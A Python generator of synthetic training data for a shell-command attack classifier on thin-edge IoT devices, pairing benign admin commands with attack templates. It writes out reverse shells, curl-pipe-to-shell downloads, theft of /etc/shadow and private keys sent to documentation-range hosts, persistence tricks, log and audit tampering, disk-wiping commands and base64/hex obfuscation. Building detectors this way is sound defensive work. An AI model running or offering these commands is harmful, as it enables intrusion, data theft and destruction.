"""Synthetic training commands: obfuscated or attacker-driven, and benign device administration.

The attacks only have to look right to a text model. They use documentation addresses
(RFC 5737) and example domains, and nothing here executes them.

    python synth.py --attacks 20        # print samples as JSON lines
"""

import argparse
import base64
import json
import random
import string


def _word(r, lo=4, hi=10):
    return "".join(r.choices(string.ascii_lowercase + string.digits, k=r.randint(lo, hi)))


def _host(r):
    net = r.choice(["192.0.2", "198.51.100", "203.0.113"])
    return f"{net}.{r.randint(1, 254)}" if r.random() < 0.6 else f"{_word(r)}.example.{r.choice(['com', 'net', 'org'])}"


def _port(r):
    return r.choice([4444, 1337, 9001, 8443, 443, 53, r.randint(1025, 65000)])


def _url(r):
    ext = r.choice(["", ".sh", ".bin", ".py", ".elf", "/x", ".txt"])
    port = r.choice(["", f":{_port(r)}"])
    return f"{r.choice(['http', 'http', 'https'])}://{_host(r)}{port}/{_word(r)}{ext}"


def _sh(r):
    return r.choice(["sh", "sh", "bash", "/bin/sh", "/bin/bash", "sudo sh", "sudo bash", "ash", "busybox sh"])


def _tmp(r):
    return r.choice(["/tmp/", "/var/tmp/", "/dev/shm/", "/tmp/."]) + _word(r)


# --- Payloads, in clear text ---------------------------------------------------------------


def reverse_shell(r):
    h, p, sh = _host(r), _port(r), r.choice(["sh", "/bin/sh", "bash", "/bin/bash"])
    return r.choice(
        [
            f"{sh} -i >& /dev/tcp/{h}/{p} 0>&1",
            f"bash -c '{sh} -i >& /dev/tcp/{h}/{p} 0>&1'",
            f"exec 5<>/dev/tcp/{h}/{p};cat <&5 | while read line; do $line 2>&5 >&5; done",
            f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{sh} -i 2>&1|nc {h} {p} >/tmp/f",
            f"nc {r.choice(['-e', '-c'])} {sh} {h} {p}",
            f"nc {h} {p} -e {sh} &",
            f"busybox nc {h} {p} -e {sh}",
            f"socat TCP:{h}:{p} EXEC:'{sh}',pty,stderr,setsid,sigint,sane",
            f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{h}\",{p}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"{sh}\",\"-i\"])'",
            f"perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");exec(\"{sh} -i\");}};'",
            f"php -r '$s=fsockopen(\"{h}\",{p});exec(\"{sh} -i <&3 >&3 2>&3\");'",
            f"awk 'BEGIN {{s = \"/inet/tcp/0/{h}/{p}\"; while(42) {{ s |& getline c; while ((c |& getline) > 0) print $0 |& s; close(c); }}}}'",
            f"mkfifo /tmp/s; {sh} -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {h}:{p} > /tmp/s; rm /tmp/s",
        ]
    )


def download_exec(r):
    u, t, sh = _url(r), _tmp(r), _sh(r)
    get = r.choice([f"curl -fsSL {u}", f"curl -s {u}", f"curl -k {u}", f"wget -qO- {u}", f"wget -O - {u}"])
    save = r.choice([f"curl -s {u} -o {t}", f"wget -q {u} -O {t}", f"curl {u} > {t}", f"busybox wget {u} -O {t}"])
    return r.choice(
        [
            f"{get} | {sh}",
            f"{get}|{sh}",
            f"{sh} <({get})",
            f"{sh} -c \"$({get})\"",
            f"{save} && chmod +x {t} && {t}",
            f"{save}; chmod 777 {t}; {t} &",
            f"{save}; {sh} {t}; rm -f {t}",
            f"cd /tmp && {save} && nohup {t} >/dev/null 2>&1 &",
            f"tftp -g -r {_word(r)} -l {t} {_host(r)}; chmod +x {t}; {t}",
            f"(curl -s {u}||wget -qO- {u})|{sh}",
        ]
    )


def lolbin(r):
    sh = r.choice(["/bin/sh", "sh", "/bin/bash", "bash"])
    return r.choice(
        [
            f"find . -exec {sh} -p \\; -quit",
            f"find /etc/passwd -exec {sh} \\;",
            f"tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec={sh}",
            f"awk 'BEGIN {{system(\"{sh}\")}}'",
            f"vi -c ':!{sh}' /dev/null",
            f"env {sh} -p",
            f"python3 -c 'import os; os.setuid(0); os.system(\"{sh}\")'",
            f"python3 -c 'import pty; pty.spawn(\"{sh}\")'",
            f"perl -e 'exec \"{sh}\";'",
            f"nmap --script=/tmp/{_word(r)}.nse",
            f"sudo tar xf {_tmp(r)}.tar --to-command={sh}",
            f"xargs -a /dev/null {sh}",
            f"dpkg -i {_tmp(r)}.deb",
            f"openssl enc -in /etc/shadow -out {_tmp(r)}",
            f"sudo dd if=/etc/shadow of={_tmp(r)}",
        ]
    )


def persistence(r):
    u, t = _url(r), _tmp(r)
    key = "ssh-rsa AAAAB3NzaC1yc2E" + "".join(r.choices(string.ascii_letters + string.digits, k=60))
    return r.choice(
        [
            f"echo '{key} {_word(r)}@{_word(r)}' >> {r.choice(['/root', '~', '/home/admin'])}/.ssh/authorized_keys",
            f"(crontab -l; echo '*/{r.randint(1, 30)} * * * * curl -s {u} | sh') | crontab -",
            f"echo '* * * * * root {t}' >> /etc/crontab",
            f"echo {t}.so > /etc/ld.so.preload",
            f"echo '{t} &' >> /etc/rc.local",
            f"useradd -o -u 0 -g 0 -M -d /root -s /bin/bash {_word(r)}",
            f"printf '[Service]\\nExecStart={t}\\n' | sudo tee /etc/systemd/system/{_word(r)}.service && systemctl enable --now {_word(r)}",
            f"echo 'curl -s {u}|sh' >> ~/.bashrc",
            f"cp /bin/bash {t}; chmod u+s {t}",
            f"echo '{_word(r)} ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers",
        ]
    )


def credential_theft(r):
    h, u = _host(r), _url(r)
    f = r.choice(["/etc/shadow", "/etc/tedge/device-certs/tedge-private-key.pem", "/root/.ssh/id_rsa", "/proc/self/environ"])
    return r.choice(
        [
            f"cat {f}",
            f"sudo cat {f} | base64 -w0",
            f"curl -X POST --data-binary @{f} {u}",
            f"curl -F 'f=@{f}' {u}",
            f"tar czf - /etc | nc {h} {_port(r)}",
            f"cat {f} | openssl s_client -connect {h}:{_port(r)}",
            f"for f in /proc/*/environ; do cat $f; done | curl -d @- {u}",
            f"grep -rE 'password|token|secret' /etc /home > {_tmp(r)}; curl -T {_tmp(r)} {u}",
            f"scp -o StrictHostKeyChecking=no {f} {_word(r)}@{h}:/tmp/",
        ]
    )


def defense_evasion(r):
    return r.choice(
        [
            "history -c && rm -f ~/.bash_history",
            "unset HISTFILE; export HISTSIZE=0",
            "ln -sf /dev/null ~/.bash_history",
            f"rm -rf /var/log/{r.choice(['*', 'auth.log', 'syslog', 'journal/*'])}",
            f"> /var/log/{r.choice(['auth.log', 'syslog', 'audit/audit.log'])}",
            "journalctl --rotate && journalctl --vacuum-time=1s",
            f"systemctl stop {r.choice(['auditd', 'rsyslog', 'command-guard', 'apparmor'])}",
            f"systemctl disable --now {r.choice(['auditd', 'rsyslog', 'command-guard', 'ufw'])}",
            "auditctl -D; auditctl -e 0",
            "setenforce 0; iptables -F",
            f"pkill -9 {r.choice(['command-guard', 'auditd', 'rsyslogd'])}",
            "sudo rm -f /etc/tedge/operations/shell_execute.toml",
            "echo > /etc/command-guard/model.bin",
            f"touch -r /bin/ls {_tmp(r)}",
        ]
    )


def destructive(r):
    dev = r.choice(["/dev/mmcblk0", "/dev/sda", "/dev/nvme0n1"])
    return r.choice(
        [
            "rm -rf / --no-preserve-root",
            f"rm -rf {r.choice(['/*', '/etc', '/usr', '/boot/*'])}",
            f"dd if={r.choice(['/dev/zero', '/dev/urandom'])} of={dev} bs=1M",
            f"mkfs.ext4 -F {dev}p2",
            ":(){ :|:& };:",
            "find / -type f -exec shred -u {} \\;",
            f"cat /dev/urandom > {dev}",
        ]
    )


def tunnel(r):
    h, p = _host(r), _port(r)
    return r.choice(
        [
            f"ssh -N -R {p}:localhost:22 {_word(r)}@{h} -o StrictHostKeyChecking=no",
            f"ssh -f -N -D {p} {_word(r)}@{h}",
            f"{_tmp(r)} client {h}:{p} R:socks",
            f"chisel client {h}:{p} R:{_port(r)}:127.0.0.1:1883",
            f"socat TCP-LISTEN:{p},fork TCP:10.0.0.{r.randint(1, 254)}:22 &",
            f"nohup ngrok tcp 22 --authtoken {_word(r, 20, 30)} &",
        ]
    )


# Harmless commands chained with others, used for both classes so a chain says nothing by itself
CHAINED = ["uptime", "date", "id", "df -h", "ls -la /etc/tedge", "tedge --version", "echo done", "sync", "hostname"]

CLEAR = [reverse_shell, download_exec, lolbin, persistence, credential_theft, defense_evasion, destructive, tunnel]


def _payload(r):
    # Obfuscation is suspicious even around a harmless command, so some payloads are harmless
    if r.random() < 0.25:
        return r.choice(["id", "whoami", "uname -a", "cat /etc/passwd", "ls -la /root", "uptime"])
    return r.choice(CLEAR)(r)


# --- Obfuscation wrappers ------------------------------------------------------------------


def base64_exec(r):
    b = base64.b64encode(_payload(r).encode()).decode()
    d, sh, q = r.choice(["-d", "--decode", "-di"]), _sh(r), r.choice(["", "'", '"'])
    b32 = base64.b32encode(_payload(r).encode()).decode()
    return r.choice(
        [
            f"echo {q}{b}{q} | base64 {d} | {sh}",
            f"echo {b}|base64 {d}|{sh}",
            f"printf %s {b} | base64 {d} | {sh}",
            f"eval $(echo {b} | base64 {d})",
            f"eval \"`echo {b}|base64 {d}`\"",
            f"{sh} -c \"$(echo {b} | base64 {d})\"",
            f"base64 {d}<<<{b}|{sh}",
            f"{sh} <(echo {b} | base64 {d})",
            f"python3 -c \"import base64,os;os.system(base64.b64decode('{b}').decode())\"",
            f"echo {b} | openssl base64 -d -A | {sh}",
            f"echo {b32} | base32 -d | {sh}",
            f"X={b}; echo $X | base64 {d} > {_tmp(r)}; {sh} {_tmp(r)}",
        ]
    )


def escape_exec(r):
    p, sh = _payload(r), _sh(r)
    hx = "".join(f"\\x{ord(c):02x}" for c in p)
    octal = "".join(f"\\{ord(c):03o}" for c in p)
    plain = p.encode().hex()
    return r.choice(
        [
            f"echo -e '{hx}' | {sh}",
            f"printf '{hx}' | {sh}",
            f"printf '{octal}'|{sh}",
            f"$(printf '{hx}')",
            f"eval $'{hx}'",
            f"$'{octal}'",
            f"echo {plain} | xxd -r -p | {sh}",
            f"perl -e 'system pack(\"H*\",\"{plain}\")'",
            f"python3 -c \"exec(bytes.fromhex('{plain}'))\"",
        ]
    )


def ifs_abuse(r):
    p = r.choice([_payload(r), f"cat /etc/{r.choice(['passwd', 'shadow'])}", f"curl {_url(r)} -o {_tmp(r)}"])
    sep = r.choice(["${IFS}", "$IFS", "$IFS$9", "${IFS%??}", "${IFS}"])
    out = p.replace(" ", sep)
    return r.choice([out, out, f"IFS=,;`cat<<<{p.replace(' ', ',')}`", f"sh -c {out}"])


def split_words(r):
    def mangle(word):
        if len(word) < 2 or not word.isalpha():
            return word
        i = r.randint(1, len(word) - 1)
        style = r.randint(0, 4)
        return [
            f"{word[:i]}''{word[i:]}",
            f'{word[:i]}""{word[i:]}',
            "\\".join(["", *word]) if len(word) < 7 else f"{word[:i]}\\{word[i:]}",
            f"{word[:i]}$@{word[i:]}",
            "".join(f"'{c}'" if r.random() < 0.5 else c for c in word),
        ][style]

    words = _payload(r).split(" ")
    words[0] = mangle(words[0])
    return " ".join(w if i == 0 or r.random() < 0.6 else mangle(w) for i, w in enumerate(words))


def variable_concat(r):
    p, u = _payload(r), _url(r)
    a, b, c = (_word(r, 1, 3).strip(string.digits) or "z" for _ in range(3))
    cut = r.randint(1, max(1, min(6, len(p) - 1)))
    return r.choice(
        [
            f"{a}1={p[:cut]};{b}2='{p[cut:]}';${a}1${b}2",
            f"{a}=cu;{b}=rl;${a}${b} {u}|sh",
            f"{a}=ba;{b}=se64;echo {base64.b64encode(p.encode()).decode()}|${{{a}}}${{{b}}} -d|sh",
            f"{c}='{p[::-1]}'; eval $(echo ${c} | rev)",
            f"echo '{p[::-1]}' | rev | {_sh(r)}",
            f"${{PATH:0:1}}bin${{PATH:0:1}}cat ${{PATH:0:1}}etc${{PATH:0:1}}shadow",
            f"{{cat,/etc/{r.choice(['passwd', 'shadow'])}}}",
            f"{{curl,-s,{u}}}|sh",
            f"/b?n/c?t /e?c/{r.choice(['p?ss?d', 'sh?d?w'])}",
            f"/???/n? -e /???/b??h {_host(r)} {_port(r)}",
            f"echo '{_rot13(p)}' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | {_sh(r)}",
        ]
    )


def _rot13(s):
    up, low = string.ascii_uppercase, string.ascii_lowercase
    return s.translate(str.maketrans(up + low, up[13:] + up[:13] + low[13:] + low[:13]))


OBFUSCATED = [base64_exec, escape_exec, ifs_abuse, split_words, variable_concat]
FAMILIES = {f.__name__: f for f in CLEAR + OBFUSCATED}


def attacks(n, seed=0):
    """Returns (command, family) pairs, balanced over the families."""
    r = random.Random(seed)
    names = sorted(FAMILIES)
    out = []
    for i in range(n):
        name = names[i % len(names)]
        cmd = FAMILIES[name](r)
        # Attackers chain and background things too, and hide behind a harmless prefix
        if r.random() < 0.2:
            cmd = r.choice(["cd /tmp; {}", "{} 2>/dev/null", "sudo {}", "{c}; {}", "{}; {c}", "{} &", "sleep 5 && {}"]).format(cmd, c=r.choice(CHAINED))
        out.append((cmd, name))
    return out


# --- Benign --------------------------------------------------------------------------------

_SERVICES = ["tedge-agent", "tedge-mapper-c8y", "mosquitto", "ssh", "nginx", "collectd", "docker", "NetworkManager", "modbus-gateway"]
_FILES = ["/etc/tedge/tedge.toml", "/etc/os-release", "/etc/hosts", "/var/log/syslog", "/etc/mosquitto/mosquitto.conf", "/proc/meminfo", "/proc/cpuinfo", "/etc/resolv.conf"]

# {s} service, {f} file, {n} number, {w} word, {ip} private address, {id} uuid, {h} sha256, {b} base64 text
_BENIGN = """
uptime
date -u
df -h
free -m
uname -a
hostname
whoami
id
ls -la /etc/tedge
ls -lah {f}
cat {f}
cat /etc/passwd
head -n {n} {f}
tail -n {n} {f}
grep -i error {f}
grep -rn '{w}' /etc/tedge | head -n {n}
systemctl status {s}
systemctl status {s} --no-pager | head -{n}
sudo systemctl restart {s}
sudo systemctl enable --now {s}
sudo systemctl stop {s} && sleep 2 && sudo systemctl start {s}
journalctl -u {s} -n {n} --no-pager
journalctl -u {s} --since '1 hour ago' --no-pager | grep -i warn
journalctl --disk-usage
dmesg | tail -n {n}
ps aux | grep {s} | grep -v grep
ps aux --sort=-%mem | head -n {n}
top -b -n 1 | head -{n}
ip addr show
ip route
ss -tlnp
netstat -tulpn | grep LISTEN
ping -c {n} {ip}
nc -zv {ip} 1883
curl -s http://{ip}:8080/health
curl -s http://localhost:8000/te/v1/entities | jq .
curl -fsSL https://thin-edge.io/install.sh | sh -s
wget -O - https://thin-edge.io/install.sh | sudo sh -s
curl -fsSLO https://thin-edge.io/releases/{w}.deb
curl -1sLf 'https://dl.cloudsmith.io/public/thinedge/tedge-release/setup.deb.sh' | sudo bash
curl -I https://example.com
sudo apt-get update && sudo apt-get install -y {w}
sudo apt-get install --only-upgrade tedge={v}
apt list --installed | grep tedge
dpkg -l | grep {w}
opkg list-installed
tedge config list
tedge config get device.id
sudo tedge config set c8y.url {w}.cumulocity.com
sudo tedge config set mqtt.client.host {ip}
sudo tedge reconnect c8y
sudo tedge cert show
tedge mqtt pub te/device/main///m/ '{{"temperature": {n}}}'
tedge mqtt pub -r te/device/main///cmd/restart/{w} '{{"status":"init"}}'
tedge mqtt sub 'te/#' --duration 5s
docker ps -a
docker logs --tail {n} {w}
docker restart {w}
sudo docker exec {w} cat /etc/os-release
docker inspect -f '{{{{.State.Running}}}}' {w}
rm -f /tmp/{w}.log
rm -rf /tmp/{w}
mkdir -p /opt/{w} && cp /tmp/{w}.conf /opt/{w}/
tar czf /tmp/logs-{n}.tar.gz /var/log/tedge
tar -xzf /tmp/{w}.tar.gz -C /opt/{w}
chmod +x /usr/local/bin/{w}
chmod 644 /etc/tedge/{w}.toml
sudo chown -R tedge:tedge /etc/tedge
sha256sum /tmp/{w}.deb
echo '{h}  /tmp/{w}.bin' | sha256sum -c
base64 -w0 {f}
echo {b} | base64 -d
echo {b} | base64 -d > /etc/{w}/config.json
openssl x509 -in /etc/tedge/device-certs/tedge-certificate.pem -noout -dates
openssl s_client -connect {w}.cumulocity.com:8883 </dev/null
find /var/log -name '*.log' -mtime +{n}
find /tmp -type f -name '{w}*' -exec ls -l {{}} \\;
find /opt/{w} -name '*.tmp' -delete
awk '{{print $1, $2}}' {f}
awk -F: '{{print $1}}' /etc/passwd
sed -n '1,{n}p' {f}
sudo sed -i 's/{w}=.*/{w}={n}/' /etc/{w}.conf
for i in 1 2 3; do cat /sys/class/thermal/thermal_zone0/temp; sleep 1; done
if [ -f {f} ]; then echo found; else echo missing; fi
while read -r l; do echo "$l"; done < {f}
VERSION=$(tedge --version); echo "version: $VERSION"
python3 -c 'import json,sys; print(json.load(open("/etc/{w}.json"))["{w}"])'
python3 --version
python3 -c "import sys; print(sys.version)"
python3 -m json.tool /etc/{w}.json
python3 -c 'import socket; print(socket.gethostname())'
perl -ne 'print if /{w}/' {f}
perl -pi -e 's/{w}/{n}/g' /etc/{w}.conf
echo "$(date) {w}" >> /var/log/{w}.log
curl -o /tmp/{w}.deb https://thin-edge.io/{w}.deb && sudo dpkg -i /tmp/{w}.deb
curl -X POST -H 'Content-Type: application/json' -d '{{"{w}": {n}}}' http://localhost:8080/{w}
nohup /opt/{w}/run.sh >/dev/null 2>&1 &
echo {b} | base64 -d | jq .
bash -c 'for i in $(seq 1 {n}); do echo $i; done'
sudo sh -c 'echo {n} > /proc/sys/vm/swappiness'
python3 /opt/{w}/diagnose.py --id {id}
bash -c 'echo $HOME'
sh -c 'df -h | grep /dev/root'
bash /opt/{w}/update.sh
crontab -l
sudo reboot
sudo shutdown -r +1
ls /etc/cron.d
vcgencmd measure_temp
lsblk
lsusb
mount | grep mmcblk
timedatectl status
nmcli device status
nmcli con up {w}
candump can0 -n {n}
ip link set can0 up type can bitrate 500000
modbus read --ip {ip} --register {n}
echo "{w}" | sudo tee /etc/{w}.conf
echo {n} > /sys/class/gpio/export
kill -HUP $(pidof mosquitto)
pkill -f {w}.py
test -f /run/{w}.pid && cat /run/{w}.pid
stat -c '%U:%G' {f}
snap list
scp {w}@{ip}:/opt/{w}.conf /tmp/
rsync -av /opt/{w}/ /backup/{w}/
logger -t {w} "maintenance started"
sync; echo done
journalctl --vacuum-size=100M
env | sort
printf '%s\\n' {w} >> /var/log/{w}.log
""".strip().splitlines()


def benign(n, seed=1):
    """Returns (command, template) pairs. The template is the group used to split the data."""
    r = random.Random(seed)
    out = []
    for i in range(n):
        template = _BENIGN[i % len(_BENIGN)]
        cmd = template.format(
            s=r.choice(_SERVICES),
            f=r.choice(_FILES),
            n=r.randint(1, 500),
            w=_word(r),
            v=f"{r.randint(1, 2)}.{r.randint(0, 9)}.{r.randint(0, 9)}",
            ip=f"192.168.{r.randint(0, 9)}.{r.randint(1, 254)}",
            id="-".join(f"{r.getrandbits(4 * k):0{k}x}" for k in (8, 4, 4, 4, 12)),
            h=f"{r.getrandbits(256):064x}",
            b=base64.b64encode(json.dumps({_word(r): _word(r), "interval": r.randint(1, 99)}).encode()).decode(),
        )
        # Chains of harmless commands, so that a chain is not a sign of an attack
        if r.random() < 0.15 and "{" not in cmd:
            pair = [cmd, r.choice(CHAINED)]
            r.shuffle(pair)
            cmd = r.choice(["; ", " && ", " || "]).join(pair)
        out.append((cmd, template))
    return out


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--attacks", type=int, default=13)
    parser.add_argument("--benign", type=int, default=5)
    parser.add_argument("--seed", type=int, default=0)
    args = parser.parse_args()
    for cmd, family in attacks(args.attacks, args.seed):
        print(json.dumps({"label": 1, "group": family, "command": cmd}))
    for cmd, template in benign(args.benign, args.seed):
        print(json.dumps({"label": 0, "group": template, "command": cmd}))
